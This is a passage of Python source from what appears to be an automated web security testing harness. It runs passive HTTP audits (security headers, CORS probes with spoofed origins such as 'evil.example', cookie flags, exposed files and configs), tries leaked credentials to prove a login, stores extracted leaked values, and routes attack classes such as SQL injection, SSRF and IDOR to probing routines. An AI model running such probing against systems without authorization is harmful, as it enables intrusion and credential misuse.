    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn = runtime["request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    if not endpoint or method not in ("GET", "HEAD", "OPTIONS"):
        return None

    req_headers = {"Origin": "https://evil.example"} if attack == "cors" else {}
    used_anon_iso = False
    _iso_fn = runtime.get("isolated_request_fn") if isinstance(runtime, dict) else None
    _rt_task_auth = runtime.get("task_auth") if isinstance(runtime, dict) else None
    _rt_auth_cap = runtime.get("auth_cap") if isinstance(runtime, dict) and isinstance(runtime.get("auth_cap"), dict) else {}
    _needs_iso_anon = (
        not isinstance(_rt_task_auth, dict)
        or (str(_rt_task_auth.get("identity_id") or "").strip() not in ("", "anonymous"))
        or (_rt_task_auth.get("anonymous") is False)
        or (_rt_auth_cap.get("mode") not in (None, "", "stateless_or_none"))
    )
    _try_anon_first = (
        os.environ.get("FX_PASSIVE_ANON_FIRST", "1").strip() != "0"
        and attack in ("config_disclosure", "sensitive_file", "dir_listing")
        and not task.get("requires_auth")
        and not task.get("identity_id")
        and not task.get("pin_session")
        and callable(_iso_fn)
        and _needs_iso_anon
    )
    try:
        if _try_anon_first:
            resp = _iso_fn(method, endpoint, headers=req_headers, timeout=10, allow_redirects=False)
            used_anon_iso = True
            if getattr(resp, "status_code", None) in (401, 403):
                resp = req_fn(method, endpoint, headers=req_headers, timeout=10, allow_redirects=False)
                used_anon_iso = False
        else:
            resp = req_fn(method, endpoint, headers=req_headers, timeout=10, allow_redirects=(attack == "missing_headers"))
    except Exception as exc:                                      # noqa: BLE001
        err_msg = f"passive audit request failed ({type(exc).__name__}): {auth.redact(str(exc))}"
        att = mk_att(task, method, endpoint, None, None, "", False, err_msg, source=f"passive:{attack}")
        att["assert_supported"] = False
        att["assert_state"] = "not_evaluated"
        att["assert_error"] = True
        att["primary_failure"] = "transport_error"
        if attempts_out is not None:
            _project_assert_fields(att)
            attempts_out.append(att)
        return None

    low = _lower_headers(getattr(resp, "headers", None))
    set_cookies = _extract_set_cookies(resp)
    body = getattr(resp, "text", None) or ""
    st = getattr(resp, "status_code", None)

    result_head = ""
    ev_body = body
    l0_session_cookie_names = []
    parsed_cookies = []
    primary_source_ref = None
    kind = {
        "missing_headers": "missing_headers",
        "cookie_flags": "cookie_flags",
        "cors": "cors",
        "sensitive_file": "sensitive_file",
        "dir_listing": "dir_listing",
        "config_disclosure": "config",
        "token_storage": "token_storage",
    }.get(attack, attack)

    headers_audit = None
    if attack == "missing_headers":
        missing = [h for h in _SEC_HEADERS if not low.get(h, "").strip()]
        weak = []
        xfo = low.get("x-frame-options", "").strip().upper()
        if xfo and xfo not in ("DENY", "SAMEORIGIN"):
            weak.append("x-frame-options")
        csp = low.get("content-security-policy", "").strip()
        if csp:
            dirs = re.sub(r"https?://\S+", "", csp, flags=re.I).lower()
            if "unsafe-inline" in dirs or "unsafe-eval" in dirs:
                weak.append("content-security-policy")
        present_hdrs = {h: low.get(h, "").strip() for h in _SEC_HEADERS if low.get(h, "").strip()}
        headers_audit = {"missing": missing, "weak": weak, "present": present_hdrs}
        ev_body = json.dumps(headers_audit, ensure_ascii=False)
        result_head = json.dumps({"status": st, **headers_audit}, ensure_ascii=False)
    elif attack == "cors":
        acao = low.get("access-control-allow-origin", "")
        acac = low.get("access-control-allow-credentials", "")
        tested_origin = req_headers.get("Origin") or "https://evil.example"
        extra_cors_origins: list[str] = []
        if os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() != "0":
            try:
                t_host = (urllib.parse.urlsplit(endpoint).hostname or "").strip().lower()
            except ValueError:
                t_host = ""
            if not (acao and acao.strip().lower() in ("*", tested_origin.lower()) and acac.strip().lower() == "true"):
                extra_cors_origins.append("null")
                if t_host:
                    extra_cors_origins.append(f"https://{t_host}.parallax-canary.invalid")
                    extra_cors_origins.append(f"https://evil-{t_host}")
        for alt_orig in extra_cors_origins:
            try:
                ra = req_fn(method, endpoint, headers={"Origin": alt_orig}, timeout=8, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                continue
            la = _lower_headers(getattr(ra, "headers", None))
            ca = la.get("access-control-allow-origin", "").strip()
            cc = la.get("access-control-allow-credentials", "").strip()
            if ca and ca.lower() == alt_orig.lower() and cc.lower() == "true":
                acao, acac, tested_origin = ca, cc, alt_orig
                req_headers = {"Origin": alt_orig}
                resp = ra
                st = getattr(ra, "status_code", st)
                break
        cors_obs = {
            "origin": tested_origin,
            "cors": {
                "access-control-allow-origin": acao,
                "access-control-allow-credentials": acac,
            },
        }
        ev_body = json.dumps(cors_obs, ensure_ascii=False)
        result_head = json.dumps({"status": st, **cors_obs}, ensure_ascii=False)
    elif attack == "cookie_flags":
        # 仅消费本次原始响应或 l0_http/ 原始签发记录；默认不回退读 l0_headers.json 摘要。
        import slot_asserts as _sa
        parsed_cookies = []
        primary_source_ref = None
        for raw_sc in set_cookies:
            if isinstance(raw_sc, str):
                for part in _sa._split_set_cookie_header(raw_sc):
                    pc = _sa._parse_set_cookie(part)
                    if pc is not None:
                        pc["source_ref"] = "live:http_response"
                        parsed_cookies.append(pc)
            else:
                pc = _sa._parse_set_cookie(raw_sc)
                if pc is not None:
                    pc["source_ref"] = "live:http_response"
                    parsed_cookies.append(pc)
        if parsed_cookies:
            primary_source_ref = "live:http_response"

        l0_session_cookie_names = _load_l0_auth_session_cookie_names(rundir, endpoint) if rundir else []
        if not parsed_cookies and rundir:
            parsed_cookies = _load_l0_http_cookie_records(rundir, endpoint)
            if parsed_cookies:
                primary_source_ref = parsed_cookies[0].get("source_ref")
        set_cookies = parsed_cookies
        ev_body = json.dumps({"set_cookies": parsed_cookies}, ensure_ascii=False)
        result_head = json.dumps({"status": st, "set_cookies": parsed_cookies}, ensure_ascii=False)

    cred_login_proof = None
    cred_probe_refs: list[str] = []
    if (
        attack == "credential_in_asset"
        and isinstance(st, int)
        and not isinstance(st, bool)
        and 200 <= st < 300
        and body
    ):
        cred_login_proof, cred_probe_refs = _verify_credential_in_asset_online(
            task, endpoint, body, rundir, runtime,
        )

    extra_ctx = None
    if attack == "cookie_flags" and l0_session_cookie_names:
        extra_ctx = {"session_cookie_names": l0_session_cookie_names}
    elif attack == "credential_in_asset" and isinstance(cred_login_proof, dict):
        extra_ctx = {"login_proof": dict(cred_login_proof)}
    eff_actor_id = "anonymous" if used_anon_iso else (getattr(resp, "identity_used", None) or "anonymous")
    ctx = _build_ctx(task, actor_id=eff_actor_id,
                     req_method=method, req_url=endpoint, req_headers=req_headers,
                     resp=resp, runtime=runtime, extra=extra_ctx)
    if set_cookies:
        ctx["response"]["set_cookies"] = set_cookies
    req_args_payload = {"url": endpoint}
    if req_headers:
        req_args_payload["headers"] = dict(req_headers)
    verdict = evidence_assert.assess_evidence(
        kind, ev_body, json.dumps(req_args_payload, ensure_ascii=False), st, result_head, context=ctx,
    )
    if attack == "cookie_flags" and not parsed_cookies:
        verdict = dict(verdict)
        verdict["passed"] = False
        verdict["tier"] = evidence_assert.TIER_T1
        verdict["reason"] = "未取得原始签发响应（当前响应与 l0_http/ 均无同源 Set-Cookie 原始记录），无法确认会话 Cookie 安全属性"
    elif attack == "cookie_flags":
        ck_assess = ctx.get("cookie_flags_assessment") if isinstance(ctx.get("cookie_flags_assessment"), dict) else {}
        viols = ck_assess.get("violations") if isinstance(ck_assess.get("violations"), list) else []
        if viols and isinstance(viols[0], dict) and viols[0].get("source_ref"):
            primary_source_ref = viols[0]["source_ref"]
    passed = bool(verdict.get("passed"))
    reason = str(verdict.get("reason") or "")
    supported = bool(verdict.get("supported"))
    raw_resp_text = getattr(resp, "text", None) or ""
    # 文件/静态资源凭据原文仅供内存断言使用。审计、attempt 和 finding 共用脱敏观察，严禁明文密钥落盘。
    if attack == "sensitive_file":
        ev_body = str((verdict.get("proposition") or {}).get("observed") or reason)
    elif attack in ("credential_in_asset", "token_storage", "config_disclosure"):
        if attack == "token_storage":
            ev_body = str((verdict.get("proposition") or {}).get("observed") or reason)
        mask_pairs = [
            (cval, f"<redacted:sha256:{hashlib.sha256(cval.encode('utf-8')).hexdigest()[:12]}>")
            for _ck, cval in evidence_assert.credential_candidates(raw_resp_text)
            if isinstance(cval, str) and cval
        ]
        ev_body = _scrub_cred_secrets(ev_body, mask_pairs)
        reason = _scrub_cred_secrets(reason, mask_pairs)
        if attack == "config_disclosure":
            _dsn_pw_re = re.compile(r"([a-zA-Z][a-zA-Z0-9+.-]*://[^:/@\s\"']+):([^@\s\"']+)@")
            ev_body = _dsn_pw_re.sub(r"\1:<redacted>@", ev_body)
            reason = _dsn_pw_re.sub(r"\1:<redacted>@", reason)
        if isinstance(verdict, dict) and isinstance(verdict.get("proposition"), dict):
            verdict = dict(verdict)
            verdict["proposition"] = {
                pk: (
                    _dsn_pw_re.sub(r"\1:<redacted>@", _scrub_cred_secrets(pv, mask_pairs))
                    if (attack == "config_disclosure" and isinstance(pv, str))
                    else (_scrub_cred_secrets(pv, mask_pairs) if isinstance(pv, str) else pv)
                )
                for pk, pv in verdict["proposition"].items()
            }
    ref, ln, lp = audit_fn(rundir, method=method, url=endpoint, status=st, body=ev_body[:600],
                           identity=eff_actor_id, source=f"passive:{attack}")
    if (rundir and isinstance(st, int) and 200 <= st < 300
            and attack in ("config_disclosure", "sensitive_file") and raw_resp_text):
        ep_origin = contracts.url_origin(endpoint)
        if ep_origin:
            try:
                import artifact_ingest as _aing
                if _aing.artifact_ingest_enabled():
                    _aing.ingest_leaked_artifact(
                        raw_resp_text,
                        source_url=endpoint,
                        target_origin=ep_origin,
                        rundir=rundir,
                        source_ref=ref or "",
                        source_task_id=str(task.get("task_id") or ""),
                    )
            except Exception:                                     # noqa: BLE001
                pass
            try:
                extracted = outputs.extract(raw_resp_text)
            except Exception:                                     # noqa: BLE001
                extracted = {}
            for _name, _item in (extracted or {}).items():
                if not isinstance(_item, dict):
                    continue
                _val = _item.get("value")
                if not isinstance(_val, str) or not _val.strip():
                    continue
                _dkind = state.classify_derived_artifact_kind(_name, _val)
                if not _dkind:
                    continue
                try:
                    state.record_derived_artifact(
                        rundir,
                        {
                            "kind": _dkind,
                            "name": str(_name),
                            "value": _val.strip(),
                            "origin": endpoint,
                            "source_task_id": str(task.get("task_id") or ""),
                            "source_ref": ref or "",
                        },
                        target_origin=ep_origin,
                    )
                except (ValueError, OSError):
                    continue
    all_ev_refs = [r for r in dict.fromkeys(([ref] if ref else []) + list(cred_probe_refs or [])) if r]
    att = mk_att(task, method, endpoint, None, st, ev_body[:200], bool(passed and supported), reason, source=f"passive:{attack}")
    att["identity_used"] = eff_actor_id
    att.update(_verdict_attempt_fields(verdict))
    if isinstance(cred_login_proof, dict):
        att["login_proof"] = dict(cred_login_proof)
    attach_att(att, ev_ref=ref, ev_refs=all_ev_refs or None, log_path=lp, audit_line=ln)
    if not (passed and supported):
        fnd = _t2_finding_for(
            task, verdict, attack=attack, endpoint=endpoint, method=method,
            reason=reason, evidence_ref=ref, evidence_refs=all_ev_refs,
            body=ev_body, source=f"harness:passive_http_audit:{attack}")
        if fnd is not None:
            _project_assert_fields(att, fnd)
        _append_attempt(att, attempts_out)
        return fnd
    return _commit_confirmed_finding(
        task, [att], attempts_out, attack=attack, endpoint=endpoint, method=method,
        title=(f"前端 Web Storage 明文存储 Bearer 会话令牌（{endpoint}）：{reason[:120]}"
               if attack == "token_storage" else f"{endpoint} {reason[:120]}"),
        model_evidence=ev_body, request={"method": method, "url": endpoint},
        response_short=ev_body, evidence_ref=ref, evidence_refs=all_ev_refs,
        source=f"harness:passive_http_audit:{attack}", reason=reason, verdict=verdict,
        extra_fields={
            "identity_used": eff_actor_id,
            **({"source_ref": primary_source_ref} if attack == "cookie_flags" and primary_source_ref else {}),
            **({"headers_audit": headers_audit} if attack == "missing_headers" and headers_audit is not None else {}),
            **({"login_proof": dict(cred_login_proof)} if isinstance(cred_login_proof, dict) else {}),
        },
    )


def _with_primitive_task_attack(fn):
    """包装原语入口：把任务 attack 写入工具层线程上下文，确保反 CSRF 跟随严格排除 attack=csrf。"""
    import functools

    @functools.wraps(fn)
    def _wrapped(*args, **kwargs):
        task_val = args[0] if args and isinstance(args[0], dict) else kwargs.get("task")
        prev = tools.set_task_attack((task_val or {}).get("attack") if isinstance(task_val, dict) else "")
        try:
            return fn(*args, **kwargs)
        finally:
            tools.set_task_attack(prev or "")

    return _wrapped


run_multi_actor_replay = _with_primitive_task_attack(run_multi_actor_replay)
run_state_snapshot_diff = _with_primitive_task_attack(run_state_snapshot_diff)
run_param_differential = _with_primitive_task_attack(run_param_differential)
run_passive_http_audit = _with_primitive_task_attack(run_passive_http_audit)

_PRIMITIVE_DISPATCH = {
    "multi_actor_replay": run_multi_actor_replay,
    "state_snapshot_diff": run_state_snapshot_diff,
    "param_differential": run_param_differential,
    "passive_http_audit": run_passive_http_audit,
}


_ATTACK_DEFAULT_PRIMITIVE = {
    "sqli": "param_differential",
    "xss": "param_differential",
    "upload": "param_differential",
    "cmdi": "param_differential",
    "ssti": "param_differential",
    "xxe": "param_differential",
    "ssrf": "param_differential",
    "path_traversal": "param_differential",
    "lfi": "param_differential",
    "weak_reset_token": "param_differential",
    "verbose_error": "param_differential",
    "graphql": "param_differential",
    "type_confusion": "param_differential",
    "oauth_redirect": "param_differential",
    "proto_pollution": "param_differential",
    "deserialization": "param_differential",
    "unauth_access": "multi_actor_replay",
    "idor": "multi_actor_replay",
    "func_authz": "multi_actor_replay",
    "auth_bypass": "multi_actor_replay",
    "jwt_alg_none": "multi_actor_replay",
    "stale_session": "multi_actor_replay",
    "csrf": "state_snapshot_diff",
    "mass_assignment": "state_snapshot_diff",
    "state_change": "state_snapshot_diff",
    "config_disclosure": "passive_http_audit",
    "credential_in_asset": "passive_http_audit",
    "token_storage": "passive_http_audit",
    "sensitive_file": "passive_http_audit",
    "dir_listing": "passive_http_audit",
    "cors": "passive_http_audit",
    "missing_headers": "passive_http_audit",
    "cookie_flags": "passive_http_audit",
}


def run_primitive(task, attempts, runtime, *, attempts_out=None):
    """按任务的 primitive 字段（或 attack 缺省原语）分发到四类通用原语，未命中或 ctf 无旗 T3 时按需接入双档深层验证。"""
    t = task if isinstance(task, dict) else {}
    atk = str(t.get("attack") or "").strip().lower()
    pname = str(t.get("primitive") or "").strip()
    if not pname:
        pname = _ATTACK_DEFAULT_PRIMITIVE.get(atk, "")
    fn = _PRIMITIVE_DISPATCH.get(pname)
    res = None
    if fn is not None:
        res = fn(t, attempts, runtime, attempts_out=attempts_out)
        if res is not None:
            if fn is run_param_differential:
                return res
            import deep_verify
            can_cont = (
                isinstance(res, dict)
                and isinstance(runtime, dict)
                and res.get("tier") != evidence_assert.TIER_T2
                and not res.get("ctf_flag_matched")
                and not res.get("ctf_flag_value")
                and deep_verify.deep_verify_enabled()
                and deep_verify.resolve_verify_mode(runtime.get("profile")) == "ctf_extract"
                and deep_verify.ctf_continue_on_safe_t3()
                and atk in deep_verify.SUPPORTED_ATTACKS
            )
            if not can_cont:
                return res
    if fn is not run_param_differential:
        import deep_verify
        if atk in deep_verify.SUPPORTED_ATTACKS and deep_verify.deep_verify_enabled():
            dv_t = dict(t, _skip_safe_proof=True) if res is not None else t
            dv_res = deep_verify.run_deep_verify(dv_t, attempts, runtime, attempts_out=attempts_out)
            if dv_res is not None and (res is None or dv_res.get("ctf_flag_matched") is True or dv_res.get("ctf_flag_value")):
                return dv_res
    return res
